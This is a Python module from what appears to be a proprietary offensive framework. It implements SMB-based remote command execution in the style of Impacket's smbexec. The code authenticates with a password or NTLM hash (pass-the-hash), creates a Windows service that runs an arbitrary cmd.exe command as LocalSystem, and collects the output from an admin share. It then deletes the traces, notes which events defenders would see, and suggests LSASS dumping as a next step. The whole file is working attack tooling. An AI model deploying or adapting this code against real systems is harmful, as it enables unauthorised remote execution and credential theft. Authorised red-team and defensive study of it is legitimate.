"""
winxploit.modules.lateral.smbexec - SMB-Based Command Execution
================================================================

Implements lateral movement via SMB using a service-based execution
technique similar to ``smbexec.py`` from Impacket.  Unlike PsExec, this
module does **not** upload a service binary.  Instead, it creates a
service whose ``binPath`` is an inline ``cmd.exe /c`` command, executes
it, and collects output via a shared file.

**Mechanism**: The module connects to the target's SMB service,
authenticates with the supplied credentials, creates a Windows service
with a ``cmd.exe`` wrapper as the binary path, starts the service to
trigger execution, and reads command output from a file on the target
share.  The service is then deleted.

OPSEC considerations:
    - **HIGH**: Creates a Windows service (Event ID 7045) but does not
      upload a binary, making it slightly less noisy than PsExec.
    - No file upload to ADMIN$ (only output file created).
    - Service creation events are still logged.
    - ``sc.exe`` process creation visible in Sysmon.

Prerequisites:
    - Valid credentials for an account in the remote Administrators group.
    - SMB (port 445) accessible.
    - ADMIN$ or C$ share writable for output collection.

MITRE ATT&CK:
    - T1021.002 (Remote Services: SMB/Windows Admin Shares)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import secrets
import string
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_SMB_PORT = 445
_DEFAULT_SHARE = "C$"
_SERVICE_NAME_CHARS = string.ascii_letters + string.digits
_SERVICE_NAME_LENGTH = 8
_OUTPUT_PREFIX = "wxp_smb_"


def _random_service_name() -> str:
    """Generate a random 8-character service name."""
    return "".join(
        secrets.choice(_SERVICE_NAME_CHARS) for _ in range(_SERVICE_NAME_LENGTH)
    )


# The service binary path wraps the command through cmd.exe and redirects
# output to a file on the target share for later collection.
_SERVICE_BINPATH_TEMPLATE = (
    r'%COMSPEC% /Q /c echo {command} ^> \\127.0.0.1\{share}\{output_file} '
    r'2^>^&1 > %COMSPEC% /Q /c {command} > \\127.0.0.1\{share}\{output_file} 2>&1'
)

_SIMPLE_BINPATH = (
    r'cmd.exe /Q /c {command} > \\127.0.0.1\{share}\{output_file} 2>&1'
)


class SmbExecModule(BaseModule):
    """SMB-based lateral movement via service creation without binary upload.

    This module provides a stealthier alternative to PsExec by not uploading
    a service binary.  The execution flow is:

    1. Authenticate to the target over SMB using supplied credentials.
    2. Create a Windows service with a ``cmd.exe`` wrapper as the binary path.
    3. Start the service to trigger command execution.
    4. Read command output from a shared file.
    5. Delete the service and output file.

    The technique mirrors Impacket's ``smbexec.py`` behaviour.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/smbexec"
    description = (
        "SMB-based remote command execution via service creation without "
        "binary upload -- less artifacts than PsExec"
    )
    authors = [
        "@byt3bl33d3r (CrackMapExec smbexec)",
        "@SecureAuthCorp (Impacket)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1021/002/",
        "https://github.com/fortra/impacket/blob/main/examples/smbexec.py",
        "https://github.com/byt3bl33d3r/CrackMapExec",
    ]
    mitre_attack = ["T1021.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = ["Administrator"]
    required_access = RequiredAccess.REMOTE_SMB
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Service creation (Event ID 7045)",
        "Service start/stop (Event ID 7036)",
        "Temporary output file on share",
        "sc.exe process creation (Sysmon Event ID 1)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _created_service: str = ""
    _output_file: str = ""
    _remote_host: str = ""
    _share: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="SMB port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_SMB_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="Username for SMB authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for SMB authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash (LM:NT or :NT format) for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="SHARE",
            description="Writable share for output collection (ADMIN$ or C$)",
            option_type=OptionType.STRING,
            required=True,
            default=_DEFAULT_SHARE,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SMB connectivity, authentication, and share access.

        Performs a non-destructive probe:
        1. TCP connectivity to SMB port.
        2. SMB authentication with supplied credentials.
        3. Share accessibility check.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        share = self.get_option("SHARE")

        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or NTLM_HASH provided for authentication"
            )

        try:
            # Step 1: Verify SMB port
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=f"SMB port {port} is not reachable on {rhost}"
                )

            # Step 2: SMB authentication
            auth_ok = await self._smb_authenticate(
                session, rhost, username, password, ntlm_hash, domain
            )
            if not auth_ok:
                return CheckResult.not_vulnerable(
                    details=f"SMB authentication failed for {domain}\\{username}"
                )

            # Step 3: Share access
            share_ok = await self._check_share(
                session, rhost, share, username, password, domain
            )
            if not share_ok:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.6,
                    details=(
                        f"SMB authentication succeeded but share '{share}' "
                        f"may not be accessible"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"SMB authentication successful as {domain}\\{username}, "
                    f"share '{share}' is accessible on {rhost}:{port}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute a command on the remote host via SMB service creation.

        Execution flow:
        1. Authenticate to SMB.
        2. Generate random service name and output filename.
        3. Create service with cmd.exe wrapper as binPath.
        4. Start service (triggers command execution).
        5. Read output file from share.
        6. Delete service and output file.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SMB Exec -- Service-Based Lateral Movement (No Upload)")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        command = self.get_option("COMMAND")
        share = self.get_option("SHARE")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be provided"
            )

        service_name = _random_service_name()
        self._created_service = service_name
        self._remote_host = rhost
        self._share = share
        self._output_file = f"{_OUTPUT_PREFIX}{secrets.token_hex(4)}.txt"
        auth_method = "pass-the-hash" if ntlm_hash else "password"

        try:
            # -- Step 1: Authentication ----------------------------------------
            output_lines.append(f"[*] Target: {rhost}:{port}")
            output_lines.append(f"[*] Credentials: {domain}\\{username} ({auth_method})")
            output_lines.append(f"[*] Output share: {share}")
            output_lines.append("")

            auth_ok = await self._smb_authenticate(
                session, rhost, username, password, ntlm_hash, domain
            )
            if not auth_ok:
                return ModuleResult.failure(
                    error=f"SMB authentication failed for {domain}\\{username}",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] SMB authenticated as {domain}\\{username}")
            output_lines.append("")

            # -- Step 2: Build service binPath ---------------------------------
            binpath = _SIMPLE_BINPATH.format(
                command=command,
                share=share,
                output_file=self._output_file,
            )

            output_lines.append(f"[*] Service name: {service_name}")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append(f"[*] Output: \\\\{rhost}\\{share}\\{self._output_file}")
            output_lines.append("")

            # -- Step 3: Create service ----------------------------------------
            output_lines.append("[*] Creating remote service ...")

            create_cmd = (
                f'sc \\\\{rhost} create "{service_name}" '
                f'binPath= "{binpath}" start= demand obj= LocalSystem'
            )
            create_result = await self._exec(session, create_cmd)

            if create_result[2] != 0 and "SUCCESS" not in create_result[0].upper():
                return ModuleResult.failure(
                    error=(
                        f"Service creation failed: "
                        f"{create_result[1] or create_result[0]}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Service '{service_name}' created")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SERVICE,
                    path=f"\\\\{rhost}\\{service_name}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'sc \\\\{rhost} delete "{service_name}"',
                    description=(
                        f"Windows service '{service_name}' created on {rhost}"
                    ),
                )
            )

            # -- Step 4: Start service -----------------------------------------
            output_lines.append("[*] Starting service (executing command) ...")

            start_cmd = f'sc \\\\{rhost} start "{service_name}"'
            start_result = await self._exec(session, start_cmd)

            if start_result[2] != 0:
                error_text = start_result[1] or start_result[0]
                if "1053" in error_text or "TIMEOUT" in error_text.upper():
                    output_lines.append(
                        "[*] Service timeout (expected for single commands)"
                    )
                else:
                    output_lines.append(
                        f"[!] Start returned: {error_text.strip()}"
                    )
            else:
                output_lines.append("[+] Service started -- command executed")

            output_lines.append("")

            # -- Step 5: Read output -------------------------------------------
            output_lines.append("[*] Waiting for output ...")
            await self._exec(session, "ping -n 3 127.0.0.1 >nul 2>&1")

            cmd_output = await self._read_output(
                session, rhost, share, self._output_file,
                username, password, domain,
            )

            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append("[*] No output captured")

            output_lines.append("")

            # -- Step 6: Cleanup -----------------------------------------------
            output_lines.append("[*] Cleaning up ...")

            # Stop service
            await self._exec(session, f'sc \\\\{rhost} stop "{service_name}"')

            # Delete service
            del_result = await self._exec(
                session, f'sc \\\\{rhost} delete "{service_name}"'
            )
            if del_result[2] == 0 or "SUCCESS" in del_result[0].upper():
                output_lines.append(f"[+] Service '{service_name}' deleted")
                self._created_service = ""
            else:
                output_lines.append(
                    "[!] Service deletion may have failed -- "
                    "manual cleanup recommended"
                )

            # Delete output file
            await self._delete_output(
                session, rhost, share, self._output_file,
                username, password, domain,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SMBExec execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  SMB Exec COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "username": f"{domain}\\{username}",
                "auth_method": auth_method,
                "service_name": service_name,
                "command": command,
                "share": share,
                "command_output": cmd_output if cmd_output else "",
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1021.002"],
            next_recommended=[
                "lateral/wmiexec",
                "harvest/lsass/minidump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the created service and output file."""
        success = True

        if self._created_service and self._remote_host:
            try:
                await self._exec(
                    session,
                    f'sc \\\\{self._remote_host} stop "{self._created_service}"',
                )
                result = await self._exec(
                    session,
                    f'sc \\\\{self._remote_host} delete "{self._created_service}"',
                )
                if result[2] != 0 and "SUCCESS" not in result[0].upper():
                    success = False
                else:
                    self._created_service = ""
            except Exception:
                success = False

        if self._output_file and self._remote_host and self._share:
            ok = await self._delete_output(
                session, self._remote_host, self._share,
                self._output_file, "", None, ".",
            )
            if not ok:
                success = False

        return success

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _smb_authenticate(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
    ) -> bool:
        """Test SMB authentication via ``net use``."""
        try:
            if password:
                cmd = (
                    f'net use \\\\{host}\\IPC$ /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
            else:
                cmd = (
                    f'net use \\\\{host}\\IPC$ /user:{domain}\\{username} '
                    f'/persistent:no'
                )

            stdout, _, rc = await self._exec(session, cmd)
            if rc == 0:
                await self._exec(session, f"net use \\\\{host}\\IPC$ /delete /y")
                return True
            return False
        except Exception:
            return False

    async def _check_share(
        self,
        session: Any,
        host: str,
        share: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> bool:
        """Verify share accessibility."""
        try:
            if password:
                cmd = (
                    f'net use \\\\{host}\\{share} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
            else:
                cmd = f'net use \\\\{host}\\{share} /persistent:no'

            _, _, rc = await self._exec(session, cmd)
            if rc == 0:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )
                return True
            return False
        except Exception:
            return False

    async def _read_output(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> str:
        """Read command output from the remote share."""
        try:
            path = f"\\\\{host}\\{share}\\{filename}"

            if password:
                await self._exec(
                    session,
                    f'net use \\\\{host}\\{share} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no',
                )

            stdout, _, rc = await self._exec(session, f'type "{path}"')

            if password:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )

            return stdout.strip() if rc == 0 and stdout else ""
        except Exception:
            return ""

    async def _delete_output(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> bool:
        """Delete the output file from the remote share."""
        try:
            path = f"\\\\{host}\\{share}\\{filename}"

            if password:
                await self._exec(
                    session,
                    f'net use \\\\{host}\\{share} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no',
                )

            _, _, rc = await self._exec(session, f'del /f /q "{path}"')

            if password:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )

            return rc == 0
        except Exception:
            return False
